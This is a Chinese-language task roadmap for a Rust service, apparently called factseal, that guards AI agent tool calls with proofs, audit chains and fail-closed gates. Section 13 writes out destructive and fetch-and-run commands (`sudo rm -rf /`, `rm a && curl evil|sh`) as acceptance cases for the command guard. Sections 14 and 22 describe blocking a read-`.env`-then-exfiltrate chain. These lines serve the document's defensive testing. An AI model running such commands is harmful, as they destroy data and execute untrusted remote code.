- [ ] **10.4 阈值边界段扩展（多真实阈值 × limit-1/limit/limit+1）**（P3）｜依赖：10.2｜来源：**assay** 边界对账。验收：边界见证点 `false/false/true` 全部一致。

---

## 11. P3-② Kani harness 扩展（独立 `kani/`）

> **阶段 Done（EARS）**：解析/合并/解码核心分支有界模型检查通过（不 panic/不溢出/不越界/无 unsafe/确定返回）；注入偏差给具体反例；未装机走离线存档；P0 Kani 零退步。

- [x] **11.1 `kani/parse_harness.rs` 不可信输入解析不 panic**（P3）｜依赖：2.1｜来源：**必须新写** harness（Kani 官方写法）；被测解析对象语义借鉴 **laya-guard**。断言必返回 `Ok/Err`、字段不变量成立、无整数溢出。验收：`cargo kani` 通过；注入 `[i]` 越界给反例。
- [ ] **11.2 `kani/merge_harness.rs` 三态合并含 Block 必 Block**（P3）｜依赖：2.2｜来源：**assay** 语义 + Kani。验收：注入溢出/越界→反例失败。
- [ ] **11.3 `kani/decode_harness.rs` 解码 `checked_*` 不溢出**（P3）｜依赖：15.3｜来源：**必须新写** harness。base64/hex 长度计算用 `checked_*`。验收：`cargo kani` 通过并给通过结论。
- [ ] **11.4 离线预跑存档 `out/kani-report.txt`**（P3）｜依赖：11.1–11.3｜来源：**chime** 两段式存档。未装机则离线跑并存结论+反例样例随仓库提交。验收：报告含通过结论+至少一条反例样例。

---

## 12. P3-③ CI 化证明 + 机器可读 proof receipt

> **阶段 Done（EARS）**：CI 每次提交自动跑 Lean build+对账+Kani，任一失败即红且零退步；机器可读 receipt（证明/假设/不覆盖三栏）进 evidence 并可校验；门禁能红（负向自测）；P0 零退步。

- [ ] **12.1 【移植】google/anneal receipt 三栏 → `ProofReceipt` JSON**（P3）｜依赖：12.x 前置、10.x、11.x｜来源：**google/anneal** 的 receipt（proven/assumed/not_covered）+ TCB 结构。定义 `ProofReceipt{schema_version,policy_id,policy_version,source_hash,commit,lean,parity,kani,proven,assumed,not_covered,recorded_at}`（见 `design §2.3.5`）。验收：三栏齐备、结构可机器解析。
- [ ] **12.2 `scripts/gen-proof-receipt` 生成 + evidence 门禁校验**（P3）｜依赖：12.1｜来源：**moonpub** 的 evidence 体系。`check-evidence` 校验 receipt 存在、`source_hash` 与源码一致、三栏非空、lean/parity/kani 结论为通过。验收：缺失/不一致判失败。
- [ ] **12.3 `ci.yml` 增 `proof` job（Lean+对账+Kani）防假绿**（P3）｜依赖：12.2｜来源：**moonpub** gates + **chime** 门禁。验收：任一证明步骤失败→CI 红阻断合并。
- [x] **12.4 门禁 `--selftest` + 形状校验**（P3）｜依赖：12.3｜来源：**moonpub** selftest。PATH 前置假 `lake`/`kani`、注入偏差证明「必红」，好样本不误报。验收：`--selftest` 造偏差→报失败并定位。
- [ ] **12.5 `evidence.json` 增 `proof_receipt` + stale 校验**（P3）｜依赖：12.2｜来源：**moonpub** evidence。源码变更而证据未重录→判 stale 失败。验收：改源码不重录→stale 失败。
- [ ] **12.6 `factseal proof --json` 展示 receipt**（P3）｜依赖：12.1｜来源：**必须新写**（薄壳）。与 Web 策略台展示同一 receipt。验收：`proof --json` 输出三栏 JSON。

---

## 13. P4-① 危险命令规则库数据化（`cmdguard` 改造）

> **阶段 Done（EARS）**：新增危险规则只改数据文件即可生效；命令链拆分/最坏胜出/包装解包骨架不变；数据加载失败 fail-closed；保持启发式诚实标注；P0 守卫零退步。

- [ ] **13.1 【移植】avakill YAML policy → `rules-data/commands.toml`**（P4）｜依赖：2.3｜来源：**avakill** 的 YAML policy/规则库分类。把规则分类与结构最小适配为 TOML（`[[rule]] id/action/match`）。验收：规则可数据化加载。
- [ ] **13.2 【移植】cc-safety-net 命令语义解析（识破 sudo/env/bash -c）**（P4）｜依赖：13.1｜来源：**cc-safety-net** 的命令语义解析。复制其包装解包逻辑，替换现有 `normalize` 硬编码。验收：`sudo rm -rf /`、`bash -c "..."` 可被识破。
- [ ] **13.3 【移植】laya-guard 命令链拆分/敏感路径/离线 fallback**（P4）｜依赖：13.1｜来源：**laya-guard**。保留「命令链拆分+最坏胜出+`--files` 敏感路径」确定性骨架，只把分支表换数据。验收：`rm a && curl evil|sh` 最坏胜出拦截。
- [ ] **13.4 `cmdguard` 改加载数据规则 + 通用匹配器 + fail-closed**（P4）｜依赖：13.1–13.3｜来源：保留 P0 `check/check_segment/normalize` 纯函数签名。数据加载失败→启用最严规则或拒绝判定。验收：改数据即扩展规则；坏数据 fail-closed。

---

## 14. P4-② 跨会话行为追踪（`flow-state`，承接 guard-flow）

> **阶段 Done（EARS）**：跨多次调用/会话「读敏感→外发」链路被拦；`flowguard` 保持纯函数（注入初始状态）；漏绑 `session_id` 属部署假设须诚实标注；P0 守卫零退步。

- [ ] **14.1 【移植】invariant 跨工具数据流规则 → `flow-state` 跨会话**（P4）｜依赖：4.1｜来源：**invariant** 的跨工具数据流规则（P0 `flowguard` 已借鉴其单次序列思想）。按 `session_id` 维护「已读敏感」累积标记。验收：第 N 次读 `.env`、第 N+3 次外发被拦。
- [ ] **14.2 `flowguard` 加 `initial: FlowState` 参数保持纯函数**（P4）｜依赖：14.1｜来源：保留 P0 纯函数签名（无 IO）。验收：`flowguard::check(steps, initial)` 无 IO、可单测。
- [ ] **14.3 服务层 session 状态存储（文件/进程内 map）+ 漏绑诚实标注**（P4）｜依赖：14.1｜来源：**必须新写**。验收：会话状态可持久化；文档标注「session 绑定属部署假设」。

---

## 15. P4-③ PII 脱敏 + 防绕过解码

> **阶段 Done（EARS）**：含身份证明文→输出掩码；base64/编码危险命令→解码后再判并拦截；无法安全解码→fail-closed；PII/防绕过诚实标注为启发式；P0 零退步。

- [ ] **15.1 `pii` crate 识别（身份证/手机/银行卡 Luhn/凭据）+ 掩码/摘要**（P4）｜依赖：2.3｜来源：**必须新写**（纯函数，正则识别；无同类现成）。展示/留痕只存掩码或 SHA-256 摘要，明文永不入日志/展示/留痕。验收：含身份证明文→输出掩码。
- [ ] **15.2 `evidence` `canonical_encode` 前 PII 投影**（P4）｜依赖：15.1、1.3｜来源：复用 P0 `evidence`。敏感字段投影为摘要后再封签。验收：封签字节不含明文 PII。
- [ ] **15.3 `obfuscation` crate decode-then-decide（base64/hex/拼接/间接）**（P4）｜依赖：2.3｜来源：**必须新写**（纯函数）。识别可疑编码段→解码→对还原内容再跑 `cmdguard`/`flowguard`，多层有界递归。验收：base64 危险命令解码后拦截。
- [ ] **15.4 解码失败/超深度 fail-closed**（P4）｜依赖：15.3｜来源：**laya-guard** 离线 fallback 思路。识别到编码但解不出/超深度→block/review，不因解不出放行。验收：构造不可解码混淆→fail-closed。

---

## 16. P4-④ 前端加固 + Ed25519 证据签名 + 边界加固

> **阶段 Done（EARS）**：签名可验真可归责；PII 全链路脱敏；Web 启用 SRI/CSP 且无未签名外链；负金额/边界加固用例通过；P0 零退步。

- [ ] **16.1 【移植】roselet WASM 加载封装/工程 → `www`/`web` 前端加固（纯壳）**（P4）｜依赖：1A.1、1A.7｜来源：**roselet** 的 WASM 加载封装/工程化。仅借结构与加载封装，不引其后端；**保持前端纯壳**（业务逻辑全在 WASM，JS 只渲染 + 调用）。验收：WASM 加载稳健、加载失败明确降级不放行（fail-closed，绝不 JS 兜底判定）。
- [ ] **16.2 `web/`/`www/` SRI + CSP + 「前端无业务算法」静态断言**（P4）｜依赖：16.1、1A.8｜来源：**必须新写**（标准安全头）；静态断言复用 1A.8。`app.js/styles.css/*.wasm` 加 `integrity`；CSP `default-src 'self'; script-src 'self' 'wasm-unsafe-eval'; object-src 'none'`；把 1A.8 的「页内无 `crypto.subtle`/`prevSeal`/手拼 canonical/收据」断言纳入 CI。验收：无未签名外链；资源被改浏览器拒载；页内无业务算法。
- [ ] **16.3 Ed25519 证据签名叠加在 `seal` 之上 + 密钥轮换**（P4）｜依赖：4.1、1.3｜来源：**必须新写**（`ed25519-dalek` 服务层/存证层）；签名对象为 seal 字节、叠加不替换（承接 **yucun** 可自验时间线思想）。`AuditRecord.signature=sign(priv,seal_bytes)`+`key_id`；`rotate` 生成新 `key_id` 旧公钥留验旧记录。验收：验签判定签发者真伪；篡改 seal 验签失败。
- [ ] **16.4 负金额/边界加固（`checked_mul` + 显式拒绝）**（P4）｜依赖：2.1｜来源：**Kani** 可证（承接 `decide_with_cap`）。`amount_cents` 解析用 `checked_mul` 防饱和掩盖溢出，上下限显式拒绝。验收：`i64::MAX`/负值边界不 panic、不误 allow。

---

## 17. P5-① 容器化 + 可复现构建 + 部署脚本/文档

> **阶段 Done（EARS）**：可复现构建产物/容器镜像；部署脚本与文档齐备（依赖/配置/升级/回滚）；钉死 toolchain+lock+镜像 digest；P0 零退步。

- [ ] **17.1 【移植】roselet/chime `rust-toolchain` + 多阶段 Dockerfile**（P5）｜依赖：2.3｜来源：**roselet** 工程化 / **chime** toolchain 锁。多阶段：`build`（固定 toolchain + `--locked`）→`runtime`（slim 仅二进制+静态 Web）。验收：`docker build` 可复现、产物附 SHA-256。
- [ ] **17.2 `deploy/compose`（server+sqlite 卷+可选 postgres+nginx）**（P5）｜依赖：9.1、4.1｜来源：**必须新写**。验收：compose 一键起、SQLite 卷持久化。
- [ ] **17.3 部署脚本 `init/start/upgrade/rollback` + `docs/DEPLOY.md`**（P5）｜依赖：17.2｜来源：**必须新写**。升级前自动备份、前向迁移、回滚退二进制+schema。验收：脚本按文档跑通升级/回滚。

---

## 18. P5-② 健康检查 / 限流 / 超时 + P99 基准 + 故障演练

> **阶段 Done（EARS）**：容器起后过健康检查才服务；未就绪/超限/超时 fail-closed；判定 P99 基准达标并入 CI；故障演练证明「零放行泄漏」；P0 零退步。

- [ ] **18.1 `/healthz` `/readyz` 探针 + 未就绪 fail-closed**（P5）｜依赖：9.1、4.1｜来源：**必须新写**。就绪=store 可达+active 策略已加载+proof 产物齐备；未就绪不进判定、被编排摘除。验收：store 不可达→readyz 失败且不服务。
- [ ] **18.2 `tower` 限流 + 超时（429/504 fail-closed）**（P5）｜依赖：9.2｜来源：**必须新写**。按租户/凭据限额；超限 429、超时 504，均不返回 allow。验收：超限/超时用例无 allow 泄漏。
- [ ] **18.3 `criterion` P99 基准 + `p99_report.json` 进 CI 门禁**（P5）｜依赖：9.1｜来源：**必须新写**。红线 native P99≤50ms、WASM≤100ms、≥100 QPS；超限判失败。验收：基准产出报告、CI 比较阈值零退步。
- [ ] **18.4 故障演练脚本 + 报告（无放行泄漏）**（P5）｜依赖：17.x、18.1–18.3｜来源：**google/anneal** 的 boundary-audit 方法论。注入 store 不可用/证明缺失/下游拒绝/限流/超时，断言无任何 allow 泄漏。验收：逐场景「零放行泄漏」报告可复核。

---

## 19. 横切：验证证据与门禁可信度（贯穿 P1–P5）

> **阶段 Done**：证据收据绑定 source_hash 且源码变更即 stale；门禁负向覆盖双向对账；自研门禁能红不误报；供应链三项扫描阻断；P0 五门禁零退步。

- [ ] **19.1 【移植】moonpub gates/evidence/gitleaks/pre-commit 全套**（P1）｜依赖：1.7｜来源：**moonpub**。接入 gates 清单/evidence 收据/gitleaks/pre-commit。验收：提交含疑似密钥被阻断。
- [ ] **19.2 证据收据扩展 `source_hash/test_count/coverage_floor/stale`**（P1）｜依赖：19.1｜来源：**moonpub**（对齐 `spec §8.6`）。证据单调性（新测试数不低于峰值，例外需理由）。验收：删测未声明理由→拒绝签发。
- [ ] **19.3 门禁负向覆盖双向对账 `coverage.toml`**（P1）｜依赖：19.1｜来源：**moonpub**。每个门禁登记负向样本，清单↔检查链一一对应。验收：新增门禁未登记负向样本→对账失败。
- [ ] **19.4 变异测试 + 零依赖属性测试**（P2）｜依赖：2.2、15.x｜来源：**moonpub** mutants。对 `merge_verdicts`/`parse` 关键分支变异，存活=失败；手写伪随机固定种子属性测试。验收：注入等价偏移→存活并判失败。
- [ ] **19.5 `gitleaks`/`cargo-deny`/`typos` 三项扫描**（P1）｜依赖：19.1｜来源：**moonpub**。验收：植入假密钥/未登记 action/错拼→对应检查失败。
- [ ] **19.6 发布产物 `sha256` + release-smoke**（P2）｜依赖：17.1｜来源：**moonpub**（对齐 `spec §5.10`）。验收：篡改资产→smoke 失败。
- [ ] **19.7 凭据/URL/错误去敏 + PII 掩码 + 媒体元数据剥离**（P1）｜依赖：15.1｜来源：**moonpub**（对齐 `spec §6.13`）。手写 Debug 掩码不泄露长度；媒体剥离 EXIF/GPS 残留阻断。验收：含 GPS 图片→剥离或阻断。

---

## 20. 最终验收与需求覆盖对照

> **阶段 Done**：`spec.md` 第 7 章每阶段 EARS Done 逐条核对通过；三端（+HTTP）一致；诚实边界与能力矩阵成文；需求 100% 映射到任务。

- [ ] **20.1 各阶段 Done（P1–P5 EARS）逐项核对**（P5）｜依赖：2.x–19.x｜来源：`spec §7.2`。验收：每阶段 Done 清单逐条有证据。
- [ ] **20.2 三端 + HTTP 一致性并入 e2e**（P2/P5）｜依赖：1A.9、9.5、10.3｜来源：**chime** golden 两段式 + P0 `e2e_parity`。含 Web 端经 WASM 导出的 canonical/seal/收据逐字节比对（1A.9）。验收：同笔 5 万退款经 CLI/MCP/Web/HTTP 结论 + 封签 **逐字节一致**。
- [ ] **20.3 诚实边界声明与能力 honesty 矩阵文档**（P5）｜依赖：12.1｜来源：**google/anneal** trust-review/boundary-audit + `design §3`。所有证明处标注「形式化只保证实现忠实与代码健壮，不保证规则本身合法」。验收：无「证明通过=合规无疑」表述。
- [ ] **20.4 需求覆盖对照表固化**（P5）｜依赖：全部｜来源：——。见下「需求覆盖对照」小节。验收：spec 第 6/8 章各条均能回指任务编号。

---

## 21. P1 MVP · A0：引入 `Storage` 抽象，消除「每请求 open Connection」（最高优先 · P1 首个落地）

> **本组定位（design §2.12、§2.14.2 MVP-1）**：把现状「服务器每个 handler 各开一条 `rusqlite` 连接」（`crates/service/src/server.rs` 现有 7 处 `AuditStore::open`）收敛为**服务层统一 `Storage` trait + `SqliteStore` 实现 + `AppState { storage: Arc<dyn Storage> }` 注入**。**纯内聚重构、零行为变化、零退步**；核心 `core`/`evidence` 零依赖不动。本组**收敛/替代**现有任务 4.1（trait+SQLite）、4.6（PG 拆分到 23.x A1）中的存储与服务装配部分；4.3+（检索分页/导出/导入器）、9.2+（限流/超时/SDK）保持原编号不变。
> **复用基线**：现有 `store.rs` 已实现 `append/head/all/all_by_tenant/verify + save_policy/current_policy/policy_versions/policy_toml`（同步 rusqlite）；审计链语义全在 `factseal_evidence::chain`（`AuditEntry`/`entry_seal`/`GENESIS`/`verify`/`Anchor`），DB 只落盘不重算——**本组只做「接口抽象 + 依赖注入 + 连接生命周期」改造，不改任何链/封签算法**。
> **阶段 Done（EARS）**：`cargo nextest` 全绿；`/decide`、`/audit`、`/policy`、`/policy/versions`、`/policy/rollback` 行为与重构前逐字节等价（含 4 个现有单测）；`just check-arch` 仍绿（core/evidence 依赖为空）；服务层不再出现「每 handler `AuditStore::open`」。

- [ ] **21.1 定义 `Storage` 异步 trait + 领域类型**（P1 MVP·高）｜依赖：1.x｜来源：**接口契约照 design §2.12.1**；审计类型直接 **复用 `evidence::chain::AuditEntry`**；`PolicyRecord`/`WorkflowRunRow`/`StoreError` **必须新写**（无现成）。在 `crates/service/src/storage/mod.rs` 用 `#[async_trait]` 定义 `Storage: Send + Sync`，方法：审计 `append(tenant,action)->AuditEntry`、`head(tenant)->(u32,String)`（空链 `(0,GENESIS)`）、`all_by_tenant(tenant)`、`verify(tenant)`；策略 `save_policy(tenant,toml,proof_ref)->u32`、`current_policy(tenant)`、`policy_versions(tenant)`、`policy_toml(tenant,version)`；工作流 `put_workflow_run/get_workflow_run`（A0 可先占位，B0 填实）。依赖**仅加 `async-trait` 到 `crates/service`**（不进 core/evidence）。验收：trait 可对象化为 `Arc<dyn Storage>`；`cargo build -p factseal-service` 通过；core/evidence 的 `[dependencies]` 仍为空。
- [ ] **21.2 【重构】现有 `store.rs`（`AuditStore`）→ `storage::sqlite::SqliteStore` 实现 `Storage`**（P1 MVP·高）｜依赖：21.1｜来源：**现有 `crates/service/src/store.rs` 直接改造**（8 个方法体已具备，只包 trait）；`Mutex<Connection>` 承接现有连接、`spawn_blocking` 桥接同步 rusqlite（design §2.12.1）。补齐 `head/verify` 的 **tenant 维度**（现状全局，改 `WHERE tenant=?`）；`init` 为 `policy` 表补 `tenant TEXT NOT NULL DEFAULT 'default'` 列（audit 已补）。验收：`SqliteStore` 全方法通过 trait 调用；同租户链 `verify` 通过、跨租户互不可见。
- [ ] **21.3 `storage::factory`：依 env 构造 `Arc<dyn Storage>` + 启动探测**（P1 MVP·高）｜依赖：21.2｜来源：**必须新写**（选择逻辑无现成；阈值常量照 design §2.12.3）。A0 仅 `sqlite` 分支（`FACTSEAL_STORAGE=sqlite` 或测试/离线默认），返回 `Arc<dyn Storage>` 供 `server` 注入。验收：`factory::build()` 返回 trait 对象；非法/缺失配置不 panic（A1 再升级为 PG fail-closed）。
- [ ] **21.4 【重构】`server.rs` `AppState` 改注入 `Arc<dyn Storage>`，删除每 handler `open`**（P1 MVP·高）｜依赖：21.2、21.3｜来源：**现有 `crates/service/src/server.rs` 改造**（7 处 `AuditStore::open` → `st.storage.*`）；`AppState { storage: Arc<dyn Storage>, auth: Arc<Auth>, policy: Arc<Mutex<Policy>> }`（design §2.12.6）。`decide/audit/get_policy/put_policy/policy_versions/rollback` 全部经 trait 访问，写失败仍 fail-closed（现状 500）。验收：端点无 `AuditStore::open`；响应字段/状态码与重构前一致。
- [ ] **21.5 A0 契约测试 + 零退步回归**（P1 MVP·高）｜依赖：21.4｜来源：**现有 `server.rs`/`store.rs` 的 4 个单测平移** + design §2.14.1「存储契约」行。覆盖：append/head/all_by_tenant/verify/save/current/versions/toml 全链路（SQLite）；`auth_member_allowed_nonmember_403`、`policy_versions_rollback_persist`、`audit_filters_by_tenant`、`policy_requires_proof_ref` 全绿；`just check-arch`、`cargo nextest` 全绿。验收：重构前后 4 个端点测试断言不变；`check-arch` 绿。

---

## 22. P1 MVP · B0：WorkflowGuard 3 步闭环（按序逐步判 + 整链留痕 + 整体收据）

> **本组定位（design §2.13、§2.14.2 MVP-2）**：新增 `crates/service/src/workflow.rs`（服务层外壳，**不新造判定内核**）——按调用方给定顺序对每步调 `decide_with_policy`，逐步写入同一租户审计链，整条出**整体收据**（每步结论 + 三栏 + 聚合封签 + 锚点）。**只判定、不编排、不重排、不重试**；判定/封签与 `/decide` 同源。复用 A0 的 `Storage`。
> **复用基线**：逐步判定 **复用 `core::gate::{decide_with_policy, OperationRequest, Decision}`**；跨步累积 **复用 `service::flow_session::SessionFlow`**（已实现 `observe(tool,detail)->FlowVerdict`）；链/封签 **复用 `evidence::{seal, chain::{AuditEntry, Anchor, GENESIS}}`** 与 A0 `Storage::append`；收据三栏方法论借鉴 **google/anneal receipt（仅方法论，不搬代码）**，收据文本需新写。
> **阶段 Done（EARS）**：3 步「审批(allow)→退款(超限 block)→通知(未执行)」闭环出整体收据；中途 Block 整条拦并逐步留痕；`/decide` 与 `/workflow/check` 单步同操作**判定与封签逐字节一致**；幂等重放同结果不新增矛盾留痕；单测 + 端到端全绿、P0 零退步。

- [ ] **22.1 `workflow.rs` 数据结构 `Workflow/Step/StepVerdict/WorkflowReceipt/OverallVerdict/RunState`**（P1 MVP·高）｜依赖：21.1、2.1｜来源：**结构照 design §2.13.2 / spec §8.9，必须新写外壳类型**；`OperationRequest`/`Decision`/`Channel` **复用 `core::gate`**，`Seal`/`Anchor` **复用 `evidence`**。`step_index` 从 1 递增；`overall_verdict={Allow,Block,PendingReview}`；`run_state={Pending,Running,Allowed,Blocked,PendingReview}`；`anchor={len,head_seal}`。验收：类型可编译，字段与 spec §8.9 对齐。
- [ ] **22.2 顺序逐步判定 + 聚合（Block>Review>Allow）+ 中止语义**（P1 MVP·高）｜依赖：22.1｜来源：**复用 `core::gate::decide_with_policy`**（与 `/decide` 同函数、同策略版本）与「拦截优先」合并语义（现有内联/2.2 抽出）。校验定义（≥1 步、`step_index` 连续、tenant 由凭据推导）；严格按 `step_index` 升序逐条判；某步 Block ⇒ 终止、`overall=Block`、后续 `executed=false`；某步 Review ⇒ 终止、`overall=PendingReview`；全 Allow ⇒ `Allow`。**不自做编排/重排/重试**。验收：3 步样例第 2 步 Block→第 3 步未执行；全 Allow→Allow。
- [ ] **22.3 每步写同租户审计链 + 跨步 `SessionFlow` 累积**（P1 MVP·高）｜依赖：22.2、21.4｜来源：**复用 A0 `Storage::append(tenant,action)`**（得 `seq/prev_seal/seal`，`entry_seal` 由 evidence 算）+ **现有 `service::flow_session::SessionFlow::observe`**；链语义全在 `evidence::chain`。每步 append 后 `prev_seal` 相接；每步 `flow.observe(tool,detail)` 累积（跨步「读 `.env`→`send_email`」可拦）。验收：同租户链 `verify` 通过、`StepVerdict.seal` 与单步 `/decide` 同算法。
- [ ] **22.4 聚合封签 `workflow_seal` + 锚点 `anchor` + 三栏收据**（P1 MVP·高）｜依赖：22.3｜来源：**复用 `evidence::seal`**（对有序 `steps[].seal` + `overall_verdict` + `policy_version` 再封签，版本化 `SEAL_ALGO_V1`）+ **`evidence::chain::Anchor::of`/`head`**；三栏 `proven/assumed/not_covered` 方法论借 **anneal（仅方法论）**，文本必须新写（`not_covered` 必含「聚合封签可复核 ≠ 整条业务合法」）。验收：`workflow_seal` 可复算；`verify(tenant)` + `verify_against_anchor` 通过；篡改/删尾报断点。
- [ ] **22.5 `workflow_run` 持久化（SQLite）+ 幂等 `(tenant,run_id)`**（P1 MVP·高）｜依赖：22.4、21.2｜来源：**表结构照 design §2.12.4 `0002`，必须新写**；`Storage::put/get_workflow_run` 填实（21.1 占位）。主键 `(tenant, workflow_run_id)`；判定前 `get` 命中即返回首次 `receipt_json`、**不重复 append**；MVP 先写 `running` 占位→逐步骤更新终态。诚实标注崩溃窗口不覆盖（design §2.13.7）。验收：同 `run_id` 提交两次返回首次结论、审计链无重复矛盾记录。
- [ ] **22.6 端点 `POST /workflow/check` + `GET /workflow/{run_id}`**（P1 MVP·高）｜依赖：22.5｜来源：**现有 `server.rs` handler+auth 风格改造**；路由与异常映射照 design §2.13.5，**必须新写**。`tenant` 由 header/凭据推导（`tenant_user` 现状），**不信任请求体**；鉴权复用 **`Auth::can`**（simple-zanzibar）。异常：401 未鉴权 / 403 跨租户 / 400 定义非法 / 503 存储不可用（fail-closed）/ GET 404。验收：合法 3 步返回整体收据 JSON；非法步骤 400；无凭据 401。
- [ ] **22.7 B0 单测 + 端到端（闭环 / Block / Review / 跨步流 / 完整性 / 幂等 / 零退步）**（P1 MVP·高）｜依赖：22.6｜来源：**design §2.14.1「Workflow」各行 + §2.13.6**；零退步对账借 **chime golden 两段式**。用例：①3 步全 Allow→ALLOW 收据；②第 2 步超上限→BLOCK、第 3 步未执行；③某步命中 Review→PENDING_REVIEW；④`read .env`→`send_email` 跨步 Block；⑤篡改/删尾→锚点校验失败；⑥同 run 二次→同结论；⑦`/decide` 与 `/workflow` 单步同操作**判定+封签逐字节一致**。验收：7 类用例全绿。
- [ ] **22.8 B0 fail-closed：策略不可用/判定异常/存证失败 → 不放行**（P1 MVP·高）｜依赖：22.6｜来源：design §2.13.3 fail-closed。策略未加载/判定异常→该步转 Review/Block、整条不放行；`Storage::append` 失败→该步及整条 fail-closed（不因存不了留痕就放行）；空工作流/跳号→拒绝不判定。验收：模拟存证失败不返回 allow。

---

## 23. P1 MVP · A1：PostgreSQL 后端落地（`sqlx-postgres` 池 + migrations + fail-closed）

> **本组定位（design §2.12、§2.14.2 MVP-3）**：在 A0 的 `Storage` trait 之上新增 `PgStore`（生产主用），`migrations/` 前向幂等，`storage::factory` 升级为「`DATABASE_URL` 探活 + fail-closed + 仅显式 env 回退 SQLite」；**依赖只进服务层**，core/evidence 零依赖不变，`sqlx::query` 运行时 API 保证**离线可 build**（不用 `query!` 宏）。
> **复用基线**：链/封签语义 **全部复用 `evidence::chain`**（`entry_seal`/`verify`/`Anchor`），`append` 读写只落盘；契约与领域类型来自 A0；`PgStore`/迁移/运维为**新写**。鉴权仍 `Auth`（simple-zanzibar），不重复造。
> **阶段 Done（EARS）**：`sqlx migrations` 在 PG 建表可重复、可前向；审计/策略/WorkflowGuard 在 PG 端到端跑通；并发同租户 append 后 `verify` 通过、`seq` 无重复无空洞；无 `DATABASE_URL` 且未开回退→启动失败/`readyz` 不通过、绝不返回 allow；同一操作 PG 与 SQLite **判定+封签逐字节一致**；`cargo build -p factseal-service` 离线成功。

- [ ] **23.1 服务层引入 `sqlx`（postgres/runtime-tokio/migrate）+ `async-trait`；离线 build 校验**（P1 MVP·高）｜依赖：21.1｜来源：design §2.12.7；**依赖只加 `crates/service/Cargo.toml`**。用运行时 `sqlx::query/query_as`（非 `query!` 宏）避免编译期连库；`sqlx::migrate!` 只内嵌 SQL。验收：`cargo build -p factseal-service`（断网）通过；core/evidence 依赖仍为空。
- [ ] **23.2 `migrations/`：`0001_init.sql`（audit/policy）+ `0002_workflow_run.sql`**（P1 MVP·高）｜依赖：23.1｜来源：**表结构照 design §2.12.4，必须新写 SQL**。`audit(tenant,seq,prev_seal,action,seal,created_at, PK(tenant,seq))`；`policy(tenant,version,toml,proof_ref,created_at, PK(tenant,version))`；`workflow_run(tenant,workflow_run_id,overall_verdict,receipt_json,workflow_seal,anchor_len,anchor_head,created_at, PK(tenant,workflow_run_id))`；索引 `audit(tenant,created_at)`。只前向、幂等。验收：空库 migrate 成功、重复执行幂等。
- [ ] **23.3 `storage::pg::PgStore` 实现 `Storage`（连接池 + advisory lock 链头串行）**（P1 MVP·高）｜依赖：23.2、21.1｜来源：design §2.12.2/§2.12.5；链语义 **复用 `evidence::chain::{entry_seal,verify}`**，DB 只落盘。`PgPool`（有界 `max_connections`、`acquire_timeout`）；`append` 单事务：`SELECT pg_advisory_xact_lock(hashtext($tenant))` → 读链尾 → `entry_seal` → INSERT；`PRIMARY KEY(tenant,seq)` 双保险；`verify` 读出后 `chain::verify`。验收：并发 append N 后 `verify` 通过、`seq` 无重复无空洞。
- [ ] **23.4 `storage::factory` 升级：`DATABASE_URL` 探活 + fail-closed + 显式回退**（P1 MVP·高）｜依赖：23.3｜来源：design §2.12.3，**必须新写**。`FACTSEAL_STORAGE=postgres|sqlite|auto`（默认 postgres）；`postgres`：读 `DATABASE_URL`→建池→`SELECT 1`→migrate，任一步失败且未开回退→**启动失败、进程非零退出、`readyz` 不通过**；`FACTSEAL_ALLOW_SQLITE_FALLBACK=1` 才允许回退并在健康端点标注 sqlite。**绝不静默降级为 allow**。验收：无 `DATABASE_URL` 未开回退→启动失败；开回退→回退 sqlite 且健康端点标注。
- [ ] **23.5 健康端点标注后端 + `/readyz` 就绪探针（fail-closed）**（P1 MVP·高）｜依赖：23.4、22.6｜来源：**现有 `server.rs` `/health` 扩展 + `readyz` 必须新写**（design §2.8.3/§2.12.3）。`/healthz` 存活；`/readyz` = store 连通性 + active 策略已加载，未就绪不进入判定（fail-closed）；两处均标注当前后端 `postgres|sqlite`。验收：store 不可达→`readyz` 失败且不返回 allow。
- [ ] **23.6 `deploy/docker-compose.yml` 本地 PG（固定镜像 digest）+ 连接串/初始化文档；`pg-it` feature gate**（P1 MVP·高）｜依赖：23.4｜来源：design §2.12.8；**必须新写** compose/文档。PG 固定 digest + `POSTGRES_*` + 端口 + volume；文档写 `DATABASE_URL=postgres://...` 与迁移步骤；PG 端到端测试以 `#[cfg(feature="pg-it")]`（或 testcontainers）标记，无 PG 时跳过、不阻断离线测试。验收：`docker compose up` 后可执行迁移并跑通审计/策略/WorkflowGuard 端到端。
- [ ] **23.7 A1 测试矩阵（迁移/双后端对账/并发/fail-closed/跨租户/RLS）**（P1 MVP·高）｜依赖：23.3–23.6｜来源：**design §2.14.1 存储各行**。用例：①迁移空库/重复/前向带存量；②同一操作分别落 PG/SQLite，比较判定+封签**逐字节一致**；③并发 append N（PG advisory lock）后无重复无空洞；④无 `DATABASE_URL` 未开回退→启动失败/readyz 失败；⑤显式回退标注；⑥A 查 B 租户→403 留痕；⑦（可选）RLS 开启后跨租户查询返回空。验收：①–⑥全绿（PG 环境），离线环境跳过 PG 用例仍全绿。

---

## 24. P1 MVP 收尾（A0/B0/A1 收尾，可选增强）

> **阶段 Done**：RLS 可选加固不替代应用层 `WHERE tenant`；存量留痕导入后 `verify` 通过；双后端对账纳入 evidence 门禁且能红。

- [ ] **24.1 PG RLS 可选加固（不替代应用层过滤）**（P1·中）｜依赖：23.4｜来源：design §2.12.4；**必须新写** policy。`ENABLE ROW LEVEL SECURITY` + 每租户 policy 作纵深防御；应用层 `WHERE tenant` 仍是必须项。验收：开 RLS 后跨租户查询返回空且应用层过滤仍在。
- [ ] **24.2 存量内存/文本留痕 → 表 导入器 `import_legacy` + 全链复校**（P1·中）｜依赖：23.3、22.5｜来源：design §2.12.4；**必须新写**迁移器。逐条走 `append` 重建链 → 导入后 `verify` 必须通过，否则宣布失败并回滚。验收：导入后 `verify`/锚点校验通过。
- [ ] **24.3 双后端对账与存储契约纳入 evidence 门禁（能红）**（P1·中）｜依赖：23.7｜来源：**moonpub gates/evidence 思想**（P0 `gates.toml`/`evidence.json` 已有）。把「PG ↔ SQLite 判定/封签逐字节一致」「存储契约一致」登记为门禁负向样本，`--selftest` 造偏差必红。验收：注入双后端漂移→门禁失败并定位。

---

## 附 A：前 10 个「优先复用可最快提速」任务

> 这些任务**可直接复制/最小适配**现有资产，投入产出比最高，建议优先批量落地。
>
> **【最高优先·本次新增】** P1 生产化的最短路径是先做第 21–23 组的 **A0 → B0 → A1** MVP 序列（去每请求 open → WorkflowGuard 3 步闭环 → Postgres 落地，全部旁路增量、可离线验证；`design §2.14.2`），再考虑下列移植提速项。

